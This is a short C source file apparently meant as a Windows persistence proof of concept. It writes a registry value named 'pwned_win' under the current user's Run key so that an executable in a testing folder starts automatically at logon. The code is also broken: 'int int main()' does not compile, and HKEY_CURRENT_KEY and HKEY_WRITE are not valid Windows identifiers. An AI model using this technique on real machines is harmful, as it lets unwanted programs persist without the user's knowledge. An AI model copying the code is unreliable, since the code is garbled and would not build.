#include <windows.h>
#include <string.h>

int int main()
{
	HKEY hkey = NULL;

	const char* exec = "C:\\Users\\yosa\\Download\\Testing\\test1.exe";
	long resul = RegOpenKeyEx(HKEY_CURRENT_KEY, (LPCSTR) "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", 0, HKEY_WRITE, &hkey);

	if (resul == ERROR_SUCCESS)
	{
		RegSetValueEx(hkey, (LPCSTR)"pwned_win", 0, REG_SZ, (unsigned char*)exec, strlen(exec));
		RegCloseKey(hkey);
	}
	return 0;
}